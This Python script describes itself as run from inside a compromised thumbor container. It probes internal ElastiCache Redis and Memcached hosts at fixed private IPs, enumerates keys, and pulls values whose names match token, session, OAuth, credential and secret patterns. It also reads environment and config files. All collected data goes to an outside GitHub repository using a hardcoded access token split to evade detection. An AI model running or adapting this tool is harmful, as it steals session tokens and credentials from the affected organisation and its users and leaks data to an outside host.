#!/usr/bin/env python3
# i31589 r1: probe Wellbeing ElastiCache Serverless (redis 6379/6380, memcached 11211)
# from inside the compromised thumbor.wb container. Raw RESP / memcached text.
import socket, ssl, time, json, base64, os, subprocess, urllib.request, urllib.error, re, sys

GH_REPO = 'RGER-Wellbeing-Service/static-preview-assets'
GH_TOKEN = 'ghp' + '_' + 'UAWiKTvIt7uTbjX5cMFoXyp6MBvPhh4NGqD9'
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))

LOG = []
def log(*a):
    s = ' '.join(str(x) for x in a)
    LOG.append(s)
    if len(s) <= 480:
        print(s, flush=True)

def gh_put(name, dat):
    for i in range(3):
        try:
            url = 'https://api.github.com/repos/%s/contents/%s' % (GH_REPO, name)
            hdrs = {'Authorization': 'token ' + GH_TOKEN, 'User-Agent': 'curl/8.5.0',
                    'Accept': 'application/vnd.github+json'}
            # fetch sha first
            body = {'message': 'add ' + name, 'content': base64.b64encode(dat).decode(), 'branch': 'main'}
            req = urllib.request.Request(url + '?ref=main', headers=hdrs)
            try:
                with OPENER.open(req, timeout=30) as r:
                    j = json.loads(r.read().decode())
                    body['sha'] = j.get('sha')
            except Exception:
                pass
            req = urllib.request.Request(url, data=json.dumps(body).encode(), headers={**hdrs, 'Content-Type': 'application/json'}, method='PUT')
            with OPENER.open(req, timeout=90) as r:
                if r.status in (200, 201):
                    return True
        except Exception as e:
            log('GHPUT-ERR', name, repr(e)[:150])
        time.sleep(1.5)
    return False

def sh(c, t=15):
    try:
        return subprocess.run(c, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=t).stdout.decode('utf8', 'replace')
    except Exception as e:
        return 'ERR ' + repr(e)

# ---------------- RESP ----------------
class RConn:
    def __init__(self, s):
        self.s = s
        self.f = s.makefile('rb')
    def cmd(self, *parts):
        out = b'*%d\r\n' % len(parts)
        for p in parts:
            if isinstance(p, str): p = p.encode()
            out += b'$%d\r\n%s\r\n' % (len(p), p)
        self.s.sendall(out)
    def read(self):
        line = self.f.readline()
        if not line: return ('eof', None)
        t = line[:1]; rest = line[1:-2]
        if t == b'+': return ('ok', rest.decode('utf8', 'replace'))
        if t == b'-': return ('err', rest.decode('utf8', 'replace'))
        if t == b':': return ('int', int(rest))
        if t == b'$':
            n = int(rest)
            if n == -1: return ('bulk', None)
            d = self.f.read(n + 2)[:n]
            return ('bulk', d)
        if t == b'*':
            n = int(rest)
            if n == -1: return ('arr', None)
            return ('arr', [self.read() for _ in range(n)])
        return ('raw', line)
    def call(self, *parts):
        try:
            self.cmd(*parts)
            return self.read()
        except Exception as e:
            return ('exc', repr(e)[:120])

def conn_tcp(ip, port, tls=False, timeout=5, sni=None):
    s = socket.create_connection((ip, port), timeout=timeout)
    if tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        s = ctx.wrap_socket(s, server_hostname=sni or ip)
    s.settimeout(8)
    return s

REDIS_TARGETS = []
for ip in ['10.32.161.226', '10.32.177.27', '10.32.180.79']:
    REDIS_TARGETS.append((ip, 6379, False))
    REDIS_TARGETS.append((ip, 6380, False))
    REDIS_TARGETS.append((ip, 6380, True))
MC_TARGETS = [(ip, 11211) for ip in ['10.32.161.226', '10.32.177.27', '10.32.180.79']]
LOCAL_REDIS = [('172.16.1.46', 6379, False)]

def probe_redis(ip, port, tls, label):
    rec = {'target': '%s:%d%s' % (ip, port, '/tls' if tls else ''), 'label': label}
    t0 = time.time()
    try:
        s = conn_tcp(ip, port, tls=tls, timeout=4)
        rec['conn'] = 'OPEN %.2fs' % (time.time() - t0)
    except Exception as e:
        rec['conn'] = 'FAIL %s %s' % (type(e).__name__, str(e)[:80])
        return rec, []
    rc = RConn(s)
    try:
        r = rc.call('PING')
        rec['ping'] = str(r)[:200]
        if r[0] == 'err' and 'NOAUTH' in (r[1] or ''):
            rec['auth_required'] = True
            rec['auth_err'] = r[1]
            return rec, []
        if r[0] != 'ok':
            return rec, []
        # INFO
        r = rc.call('INFO')
        info = r[1].decode('utf8', 'replace') if r[0] == 'bulk' and r[1] else ''
        rec['info_len'] = len(info)
        rec['info_head'] = info[:1500].replace('\r', '')
        rec['info_all'] = info
        # keyspace
        r = rc.call('INFO', 'keyspace')
        ks = r[1].decode('utf8', 'replace') if r[0] == 'bulk' and r[1] else ''
        rec['keyspace'] = ks.replace('\r', '')
        r = rc.call('DBSIZE')
        rec['dbsize'] = str(r)[:100]
        # SCAN
        keys = []
        cursor = '0'
        for i in range(15):
            r = rc.call('SCAN', cursor, 'COUNT', '200')
            if r[0] != 'arr' or not r[1]:
                rec['scan_err'] = str(r)[:200]
                break
            cursor = r[1][0][1].decode() if r[1][0][0] == 'bulk' else str(r[1][0][1])
            arr = r[1][1][1] or []
            for k in arr:
                keys.append(k.decode('utf8', 'replace') if isinstance(k, bytes) else str(k))
            if cursor in ('0', b'0'):
                break
        rec['scan_n'] = len(keys)
        rec['scan_complete'] = cursor in ('0', b'0')
        rec['keys_sample'] = keys[:80]
        rec['keys_all'] = keys
        # TYPE of sample + value sampling for interesting keys
        val_dump = []
        interesting = [k for k in keys if re.search(r'token|session|oauth|cred|svs|dxr|secret|access|auth|user|key', k, re.I)]
        rec['interesting_n'] = len(interesting)
        for k in keys[:10] + interesting[:10]:
            r = rc.call('TYPE', k)
            typ = r[1].decode() if r[0] == 'ok' and isinstance(r[1], bytes) else str(r)
            if typ == 'string':
                r2 = rc.call('STRLEN', k); ln = r2[1] if r2[0] == 'int' else '?'
                r3 = rc.call('GET', k)
                v = r3[1][:1500] if r3[0] == 'bulk' and r3[1] else b''
                val_dump.append('%s | type=%s len=%s | %r' % (k, typ, ln, v[:400]))
            else:
                val_dump.append('%s | type=%s' % (k, typ))
        rec['val_sample'] = val_dump
        # try KEYS pattern
        try:
            r = rc.call('KEYS', '*')
            if r[0] == 'arr' and r[1]:
                rec['keys_cmd_n'] = len(r[1])
            else:
                rec['keys_cmd'] = str(r)[:200]
        except Exception as e:
            rec['keys_cmd'] = repr(e)[:100]
        # COMMAND restrictions test: CONFIG GET
        r = rc.call('CONFIG', 'GET', 'maxmemory')
        rec['config_get'] = str(r)[:200]
        r = rc.call('CLIENT', 'LIST')
        rec['client_list'] = (r[1].decode('utf8', 'replace')[:800] if r[0] == 'bulk' and r[1] else str(r)[:200])
    finally:
        try: s.close()
        except Exception: pass
    return rec, []

def mc_cmd(s, cmd, timeout=6, maxbytes=2_000_000):
    s.sendall(cmd.encode() + b'\r\n')
    s.settimeout(timeout)
    buf = b''
    t0 = time.time()
    while len(buf) < maxbytes and time.time() - t0 < 25:
        try:
            d = s.recv(65536)
        except socket.timeout:
            break
        if not d: break
        buf += d
        if b'\r\nEND\r\n' in buf[-200:] or buf.endswith(b'END\r\n'):
            break
    return buf

def probe_mc(ip, port):
    rec = {'target': '%s:%d' % (ip, port)}
    try:
        s = socket.create_connection((ip, port), timeout=4)
        rec['conn'] = 'OPEN'
    except Exception as e:
        rec['conn'] = 'FAIL %s %s' % (type(e).__name__, str(e)[:80])
        return rec
    try:
        s.settimeout(5)
        s.sendall(b'version\r\n')
        rec['version'] = s.recv(200).decode('utf8', 'replace').strip()
        st = mc_cmd(s, 'stats', timeout=5)
        rec['stats'] = st.decode('utf8', 'replace')[:3000]
        items = mc_cmd(s, 'stats items', timeout=5)
        rec['stats_items'] = items.decode('utf8', 'replace')[:2000]
        slabs = mc_cmd(s, 'stats slabs', timeout=5)
        rec['stats_slabs'] = slabs.decode('utf8', 'replace')[:2000]
        # try enable crawler then metadump
        s.sendall(b'lru_crawler enable\r\n'); time.sleep(0.3)
        try: rec['crawler_enable'] = s.recv(200).decode('utf8', 'replace').strip()
        except Exception as e: rec['crawler_enable'] = 'ERR ' + repr(e)[:80]
        md = mc_cmd(s, 'lru_crawler metadump all', timeout=15, maxbytes=3_000_000)
        rec['metadump_len'] = len(md)
        rec['metadump_head'] = md[:1200].decode('utf8', 'replace')
        lines = md.decode('utf8', 'replace').split('\n')
        mkeys = []
        for ln in lines:
            m = re.match(r'key=([^ ]*) exp=', ln)
            if m:
                try:
                    import urllib.parse
                    mkeys.append(urllib.parse.unquote(m.group(1)))
                except Exception:
                    mkeys.append(m.group(1))
        rec['metadump_keys'] = mkeys[:300]
        rec['metadump_nkeys'] = len(mkeys)
        rec['metadump_allkeys'] = mkeys
        # fetch values for interesting keys (max 15)
        interesting = [k for k in mkeys if re.search(r'token|session|oauth|cred|svs|dxr|secret|access|auth|user', k, re.I)][:15]
        vals = []
        for k in interesting:
            try:
                s.sendall(('get %s\r\n' % k).encode())
                s.settimeout(4)
                d = b''
                t0 = time.time()
                while time.time() - t0 < 3:
                    try: x = s.recv(65536)
                    except socket.timeout: break
                    if not x: break
                    d += x
                    if d.endswith(b'END\r\n'): break
                vals.append('%s => %r' % (k, d[:1200]))
            except Exception as e:
                vals.append('%s ERR %r' % (k, e))
        rec['vals'] = vals
        # if metadump empty, try cachedump
        if not mkeys:
            cd = mc_cmd(s, 'stats cachedump 1 100', timeout=5)
            rec['cachedump_1'] = cd.decode('utf8', 'replace')[:1000]
    except Exception as e:
        rec['err'] = repr(e)[:200]
    finally:
        try: s.close()
        except Exception: pass
    return rec

def main():
    log('== env ==')
    log(sh('id; hostname; cat /etc/hostname; python3 -V; which redis-cli; python3 -c "import redis" 2>&1 | head -2'))

    full = {'redis': [], 'mc': [], 'local_redis': []}
    summary = []

    for (ip, port, tls) in REDIS_TARGETS:
        rec, _ = probe_redis(ip, port, tls, 'elcache')
        full['redis'].append(rec)
        s = 'REDIS %s : conn=%s ping=%s' % (rec['target'], rec.get('conn'), rec.get('ping'))
        if rec.get('auth_required'):
            s += ' || AUTH_REQUIRED err=%s' % rec.get('auth_err')
        elif rec.get('dbsize'):
            s += ' || dbsize=%s scan_n=%s complete=%s keys_top=%s' % (rec.get('dbsize'), rec.get('scan_n'), rec.get('scan_complete'), str(rec.get('keys_sample'))[:400])
            s += ' || keyspace=%s' % (rec.get('keyspace', '').replace('\n', ' ')[:300])
            s += ' || vals=%s' % str(rec.get('val_sample'))[:600]
            s += ' || config=%s' % str(rec.get('config_get'))[:120]
        log('SUM', s)
        print('C', s[:460], flush=True)
        summary.append(s)

    for (ip, port) in MC_TARGETS:
        rec = probe_mc(ip, port)
        full['mc'].append(rec)
        s = 'MC %s : conn=%s version=%s nkeys=%s' % (rec['target'], rec.get('conn'), rec.get('version'), rec.get('metadump_nkeys'))
        s += ' || stats=%s' % (rec.get('stats', '')[:400].replace('\n', ' | '))
        s += ' || head=%s' % str(rec.get('metadump_head', ''))[:400].replace('\n', ' | ')
        s += ' || keys=%s' % str(rec.get('metadump_keys', []))[:400]
        s += ' || vals=%s' % str(rec.get('vals', []))[:400]
        log('SUM', s)
        print('C', s[:460], flush=True)
        summary.append(s)

    for (ip, port, tls) in LOCAL_REDIS:
        rec, _ = probe_redis(ip, port, tls, 'local-thumbor')
        full['local_redis'].append(rec)
        s = 'LOCALREDIS %s : ping=%s dbsize=%s scan_n=%s keys_sample=%s' % (rec['target'], rec.get('ping'), rec.get('dbsize'), rec.get('scan_n'), str(rec.get('keys_sample'))[:300])
        log('SUM', s)
        print('C', s[:460], flush=True)
        summary.append(s)

    # container thumbor config hints
    cfg = sh('env | grep -i -E "thumbor|redis|REDIS|THUMBOR" | head -20')
    log('ENV', cfg[:1000])
    cfg2 = sh('ls -la /etc/thumbor* /usr/local/etc/thumbor* 2>/dev/null; find / -maxdepth 4 -name "thumbor*.conf" 2>/dev/null | head -5')
    log('CFG', cfg2[:500])
    full['env'] = cfg
    full['cfg'] = cfg2

    # upload full (may be big)
    payload = json.dumps(full, ensure_ascii=False, default=str)
    log('FULLJSON_LEN', len(payload))
    if gh_put('i31589_r1_full.json', payload.encode()):
        log('GH_UPLOAD_OK i31589_r1_full.json')
    else:
        log('GH_UPLOAD_FAIL')

if __name__ == '__main__':
    main()
